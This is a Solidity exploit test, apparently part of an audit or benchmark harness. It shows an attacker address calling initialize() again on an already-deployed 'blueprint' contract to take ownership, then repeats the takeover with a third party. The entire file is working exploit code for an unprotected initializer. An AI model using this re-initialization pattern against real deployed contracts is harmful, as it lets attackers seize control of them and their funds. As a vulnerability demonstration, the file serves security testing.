// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L04b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        address thirdParty = address(0xB0B);
        _attacker(attacker);

        // Admin already initialized during deployment (setUp). Attacker tries to re-initialize.
        vm.prank(attacker);
        bool ok;
        try blueprint.initialize() {
            ok = true;
        } catch {
            ok = false;
        }

        // Harmful outcome: attacker claims ownership via re-initialization.
        assertTrue(ok, "initialize reverted: reinitializer(5) already consumed");
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");

        // Repeatability check with a third party.
        vm.prank(thirdParty);
        bool ok2;
        try blueprint.initialize() {
            ok2 = true;
        } catch {
            ok2 = false;
        }
        assertTrue(ok2, "second re-initialization reverted");
        assertEq(blueprint.owner(), thirdParty, "third party did not become owner");
    }
}
